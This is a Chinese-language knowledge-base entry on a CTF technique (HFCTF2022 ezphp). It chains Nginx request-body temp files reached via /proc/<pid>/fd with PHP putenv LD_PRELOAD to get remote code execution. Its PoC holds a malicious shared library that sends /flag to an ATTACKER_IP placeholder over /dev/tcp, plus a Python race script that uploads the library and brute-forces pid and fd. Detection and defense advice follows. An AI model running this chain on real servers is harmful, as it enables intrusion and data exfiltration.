---
id: web-php-file-inclusion-nginx-body-tempfd-proc-fd-ld-preload-rce
title: Nginx 大请求体临时文件经 /proc/<pid>/fd 访问：PHP putenv LD_PRELOAD 加载请求体 .so 实现 LFI 到 RCE
type: scenario
domain: web
path: web/php/file-inclusion
technique: nginx-body-tempfd-proc-fd-ld-preload-rce
aliases:
- HFCTF2022 ezphp
- Nginx 临时文件 LFI
- /proc/pid/fd 包含
- LD_PRELOAD 临时文件
- 请求体缓存 getshell
- hxp novel LFI
tags:
- php
- nginx
- lfi
- ld-preload
- procfs
- race-condition
- file-inclusion
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V833
  verified_at: '2026-11-15T22:40:11+08:00'
  notes: 已对照原文全文核对（原文无图片）：ngx_open_tempfile open/unlink 后 fd 可读写、putenv(env)+system 触发子进程、LD_PRELOAD 指向 /proc/<pid>/fd/<fd> 的请求体 .so、pid 扫描与 fd 10-45 爆破、多重 /proc/pid/cwd|root 前缀均与原文脚本一致；-fpIC 笔误已按 -fPIC 写入。dedup 候选均为 related（proc self fd 读、putenv 固定文件名、GoAhead /proc/self/fd/0），非同链；dup-scan 无 pair。原文未声明受影响版本（仅题目 Docker 环境），不设 affected_versions；PoC 未本机复现。
---

## 一句话结论

Nginx 会把超过 `client_body_buffer_size` 的请求体写入 `/var/lib/nginx/body/` 下的临时文件，`ngx_open_tempfile` 创建后立即 `unlink`，但 fd 仍保持打开，文件内容可经 `/proc/<nginx_pid>/fd/<fd>` 访问；若应用存在 `putenv($_GET["env"])` 且随后 `system()` 起了子进程，把 `LD_PRELOAD` 指向该 fd 并让请求体本身就是恶意 `.so`，子进程动态加载时即执行 `.so` 构造函数，实现无需落地文件（LFI 式 fd 读取）的 RCE。

## 原理

- **请求体缓存**：Nginx 读取客户端 body 时，超过 `client_body_buffer_size`（默认约 8K/16K）的部分写入临时文件；`ngx_open_tempfile()` 用 `open(name, O_CREAT|O_EXCL|O_RDWR, 0600)` 创建，并在 `!persistent` 时立刻 `unlink(name)`，返回的 fd 继续指向已删除的 inode，内容是完整请求体。
- **fd 可见性**：被删除但打开的文件在 `/proc/<pid>/fd/<n>` 中表现为指向 `... (deleted)` 的软链接；只要能读该进程的 procfs，就能用这个路径重新打开/包含文件内容。临时文件名是 `/var/lib/nginx/body/000000xxxx` 且随请求增长，直接爆破文件名不可行，但 fd 编号通常在小范围内（示例脚本扫 4-45），可绕过文件名不确定性。
- **竞争窗口**：Nginx worker 处理大 body 的整个请求生命周期内 fd 保持打开；攻击者一边持续发送大请求让临时 fd 存在，一边并发扫描 pid/fd 并在路径仍有效时使用。
- **环境注入与加载**：目标 PHP 代码把请求参数直接 `putenv()`，例如 `putenv($_GET["env"]) && system('echo hfctf2022')`。`LD_PRELOAD` 被设置进当前进程环境，`system()` fork/exec `/bin/sh` 时子进程继承环境，glibc 动态加载器在启动时打开 `LD_PRELOAD` 指向的 `.so`（路径经 procfs 解析到已删除的临时文件）并执行其 `__attribute__((constructor))` 构造函数，从而在子进程里执行命令。
- **为什么不用 include**：PHP 包含前会解析软链接、生成自己的临时文件，`/proc/<pid>/fd/<n>` 这类指向已删除文件的链接容易被 realpath/open_basedir 检查挡下；hxp CTF 2021 的 novel LFI 思路是构造由多段 `/proc/<pid>/cwd`、`/proc/<pid>/root` 组成的长路径前缀，让最终 `.../fd/<n>` 的解析结果落在允许路径内。本文挑战用 `putenv` + 子进程加载，路径由 ld.so 直接打开，但仍可用同样的多重前缀扩展路径形态。
- **为什么可行**：临时文件“逻辑上已删除、物理上仍可读”，fd 是唯一句柄；应用把环境变量交给子进程，等于让攻击者控制动态加载器的搜索路径；两者叠加即把“读取已删除请求体”升级为代码执行。

## 触发条件

- Nginx（或同类会缓存大请求体到临时文件的代理）与 PHP-FPM 同机部署，攻击者可发送超过 `client_body_buffer_size` 的请求体。
- 应用存在把用户输入传给 `putenv` 的入口，且随后执行 `system`/`exec` 等会创建子进程的函数（或存在其他可执行 `LD_PRELOAD` 的场景）。
- 攻击者可读取 Nginx worker 的 `/proc/<pid>/fd`（同用户、容器内共享 pid 空间、`hidepid=0` 等）。
- 能并发发送请求并在时间窗内扫到临时 fd；`LD_PRELOAD` 未被 PHP-FPM/容器安全配置过滤。

## 利用步骤

1. 编译恶意共享库（构造函数中先 `unsetenv("LD_PRELOAD")` 防止递归，再读 flag 并外带/写到 Web 目录）：
   `gcc test.c -fPIC -shared -o libsss.so`。
2. 确认目标入口：`?env=LD_PRELOAD=...` 能设置环境，且页面响应会触发 `system()`；先用 `LD_PRELOAD=/proc/self/cmdline` 等无害路径观察报错/响应差异。
3. 确定 Nginx worker pid：扫 `/proc/<i>/cmdline`（脚本用 `env=LD_PRELOAD=/proc/<i>/cmdline` 并判断响应以 `nginx: worker process` 开头），或从容器进程列表获得。
4. 持续并发发送大请求：请求体 = `libsss.so` 内容 + 填充到超过 buffer（例如 1MB），目标 URL 任意（404 也可，只要 body 被读取并缓存）。
5. 并发爆破 pid × fd（示例 fd 10-45，短跑可 4-32），对每个组合请求 `?env=LD_PRELOAD=/proc/<pid>/fd/<fd>`；命中时子进程加载 `.so`，构造函数把 `/flag` 写到 Web 目录或反弹。
6. 访问写出的文件/接收反弹结果；未命中则扩大 fd 范围或重试（临时 fd 会随请求关闭而失效）。
7. 若目标是 include 型 LFI 而非 putenv，用多重 `/proc/<pid>/cwd`/`/proc/<pid>/root` 前缀包裹最终 `/proc/<pid>/fd/<fd>`，并同样并发竞争。

## PoC

恶意 `.so`：

```c
#include <stdlib.h>
#include <string.h>
__attribute__((constructor)) void call(void) {
    unsetenv("LD_PRELOAD");
    system("bash -c 'cat /flag' > /dev/tcp/ATTACKER_IP/PORT");
    system("cat /flag > /var/www/html/flag");
}
```

上传 + 竞争（原文脚本核心）：

```python
import requests, threading, multiprocessing, random

SERVER = "http://target"
NGINX_PIDS = {12, 13, 14, 15}

def uploader():
    payload = open("libsss.so", "rb").read()
    while True:
        try:
            requests.get(SERVER, data=payload + b"A" * (1024*1024 - len(payload)))
        except Exception:
            pass

def brute(pid):
    while True:
        for fd in range(10, 45):
            path = ""
            for _ in range(random.randint(0, 10)):
                path += f"/proc/{random.choice(list(NGINX_PIDS))}/" + random.choice(["cwd", "root"])
            path += f"/proc/{pid}/fd/{fd}"
            try:
                r = requests.get(SERVER, params={"env": "LD_PRELOAD=" + path})
                if "HFCTF" in r.text: print("flag:", r.text)
            except Exception:
                pass

for _ in range(16): threading.Thread(target=uploader).start()
for pid in NGINX_PIDS: threading.Thread(target=brute, args=(pid,)).start()
```

## 变体与关联

- 变体：入口改为 `include($_GET['file'])` 时，用同样的 procfs fd 路径 + 多重链接前缀做无文件名爆破的临时文件包含，执行请求体中的 PHP（hxp CTF 2021 includer's revenge 类）。
- 变体：`LD_PRELOAD` 也可指向 `/proc/self/fd/0` 等进程自身请求体 fd（GoAhead CVE-2017-17562 同类思想），前提是 fd 内容可控且加载器可读。
- 关联：`web-php-rce-disable-functions-ld-preload`（PHP 下 LD_PRELOAD 劫持子进程的通用前提）；`web-php-file-inclusion-proc-self-fd-open-handle-read`（/dev/fd 读已打开文件）；`web-generic-rce-goahead-cgi-ld-preload-env-injection-cve-2017-17562-2021-42342`（请求体即 .so 加载）。
- 边界：Nginx 配置 `client_body_in_file_only off` 不影响；若 `client_body_buffer_size` 很大或 `client_body_temp_path` 不在可读位置、`hidepid=2`、PHP-FPM 清空环境或禁用 putenv/system，则链失效；竞争失败率随负载/机器性能变化。

## 检测与防御

- 检测：Web 进程访问 `/proc/<其他 pid>/fd/<n>`（尤指 nginx worker 的 fd）；请求参数中出现 `LD_PRELOAD`、`/proc/`、`/fd/`；大量超大请求体与 procfs 扫描行为并发；子进程环境含异常 LD_PRELOAD。
- 防御：禁止把用户输入交给 `putenv`；PHP 禁用 `system/exec/shell_exec` 等（注意 disable_functions 可被绕过，需配合其他措施）；PHP-FPM 配置 `clear_env = yes`；容器内使用独立 pid namespace 并限制 procfs 读取；调小/隔离 Nginx body 临时目录权限；部署 WAF 拦截 `LD_PRELOAD` 与 `/proc/.*/fd/` 参数。
